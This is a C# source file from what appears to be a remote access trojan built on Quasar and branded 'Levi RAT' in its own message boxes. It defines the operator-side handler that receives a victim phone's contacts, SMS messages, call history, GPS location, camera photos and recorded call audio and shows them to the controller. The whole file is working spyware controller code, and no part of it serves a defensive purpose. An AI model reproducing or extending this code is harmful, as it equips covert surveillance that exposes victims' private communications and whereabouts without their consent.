using Quasar.Common.Messages;
using Quasar.Common.Models;
using Quasar.Common.Networking;
using Quasar.Server.Forms;
using Quasar.Server.Networking;
using System;
using System.Collections.Generic;
using System.Linq;
using System.Windows.Forms;

namespace Quasar.Server.Messages
{
    /// <summary>
    /// Handles messages for phone control functionality on the server side.
    /// </summary>
    public class PhoneHandler : MessageProcessorBase<object>
    {
        private readonly Client _client;
        private FrmPhoneControl _phoneForm;

        public PhoneHandler(Client client) : base(true)
        {
            _client = client;
        }

        public void SetPhoneForm(FrmPhoneControl form)
        {
            _phoneForm = form;
        }

        public override bool CanExecute(IMessage message) => message is DoPhoneConnectResponse ||
                                                             message is GetPhoneContactsResponse ||
                                                             message is GetPhoneSmsResponse ||
                                                             message is GetPhoneCallsResponse ||
                                                             message is GetPhoneLocationResponse ||
                                                             message is DoPhoneTakePictureResponse ||
                                                             message is DoPhoneRecordCallResponse;

        public override bool CanExecuteFrom(ISender sender) => sender == _client;

        public override void Execute(ISender sender, IMessage message)
        {
            switch (message)
            {
                case DoPhoneConnectResponse msg:
                    ExecuteConnectResponse(msg);
                    break;
                case GetPhoneContactsResponse msg:
                    ExecuteGetContactsResponse(msg);
                    break;
                case GetPhoneSmsResponse msg:
                    ExecuteGetSmsResponse(msg);
                    break;
                case GetPhoneCallsResponse msg:
                    ExecuteGetCallsResponse(msg);
                    break;
                case GetPhoneLocationResponse msg:
                    ExecuteGetLocationResponse(msg);
                    break;
                case DoPhoneTakePictureResponse msg:
                    ExecuteTakePictureResponse(msg);
                    break;
                case DoPhoneRecordCallResponse msg:
                    ExecuteRecordCallResponse(msg);
                    break;
            }
        }

        private void ExecuteConnectResponse(DoPhoneConnectResponse msg)
        {
            SynchronizationContext.Post(val =>
            {
                var response = (DoPhoneConnectResponse)val;
                MessageBox.Show(response.Message, response.Success ? "Connexion réussie" : "Erreur de connexion", 
                    MessageBoxButtons.OK, response.Success ? MessageBoxIcon.Information : MessageBoxIcon.Error);
            }, msg);
        }

        private void ExecuteGetContactsResponse(GetPhoneContactsResponse msg)
        {
            SynchronizationContext.Post(val =>
            {
                var response = (GetPhoneContactsResponse)val;
                if (_phoneForm != null)
                {
                    _phoneForm.UpdateContacts(response.Contacts);
                }
                else
                {
                    MessageBox.Show($"Contacts reçus: {response.Contacts.Count}", "Levi RAT", MessageBoxButtons.OK, MessageBoxIcon.Information);
                }
            }, msg);
        }

        private void ExecuteGetSmsResponse(GetPhoneSmsResponse msg)
        {
            SynchronizationContext.Post(val =>
            {
                var response = (GetPhoneSmsResponse)val;
                if (_phoneForm != null)
                {
                    _phoneForm.UpdateSms(response.Messages);
                }
                else
                {
                    MessageBox.Show($"SMS reçus: {response.Messages.Count}", "Levi RAT", MessageBoxButtons.OK, MessageBoxIcon.Information);
                }
            }, msg);
        }

        private void ExecuteGetCallsResponse(GetPhoneCallsResponse msg)
        {
            SynchronizationContext.Post(val =>
            {
                var response = (GetPhoneCallsResponse)val;
                if (_phoneForm != null)
                {
                    _phoneForm.UpdateCalls(response.Calls);
                }
                else
                {
                    MessageBox.Show($"Appels reçus: {response.Calls.Count}", "Levi RAT", MessageBoxButtons.OK, MessageBoxIcon.Information);
                }
            }, msg);
        }

        private void ExecuteGetLocationResponse(GetPhoneLocationResponse msg)
        {
            SynchronizationContext.Post(val =>
            {
                var response = (GetPhoneLocationResponse)val;
                if (response.Location != null)
                {
                    if (_phoneForm != null)
                    {
                        _phoneForm.UpdateLocation(response.Location);
                    }
                    else
                    {
                        MessageBox.Show($"Localisation: {response.Location.Latitude}, {response.Location.Longitude}\nAdresse: {response.Location.Address}", 
                            "Levi RAT", MessageBoxButtons.OK, MessageBoxIcon.Information);
                    }
                }
            }, msg);
        }

        private void ExecuteTakePictureResponse(DoPhoneTakePictureResponse msg)
        {
            SynchronizationContext.Post(val =>
            {
                var response = (DoPhoneTakePictureResponse)val;
                if (response.ImageData != null && response.ImageData.Length > 0)
                {
                    if (_phoneForm != null)
                    {
                        _phoneForm.UpdatePicture(response.ImageData);
                    }
                    else
                    {
                        MessageBox.Show($"Photo reçue: {response.ImageData.Length} bytes", "Levi RAT", MessageBoxButtons.OK, MessageBoxIcon.Information);
                    }
                }
            }, msg);
        }

        private void ExecuteRecordCallResponse(DoPhoneRecordCallResponse msg)
        {
            SynchronizationContext.Post(val =>
            {
                var response = (DoPhoneRecordCallResponse)val;
                if (response.AudioData != null && response.AudioData.Length > 0)
                {
                    MessageBox.Show($"Enregistrement reçu: {response.AudioData.Length} bytes", "Levi RAT", MessageBoxButtons.OK, MessageBoxIcon.Information);
                }
            }, msg);
        }
    }
}

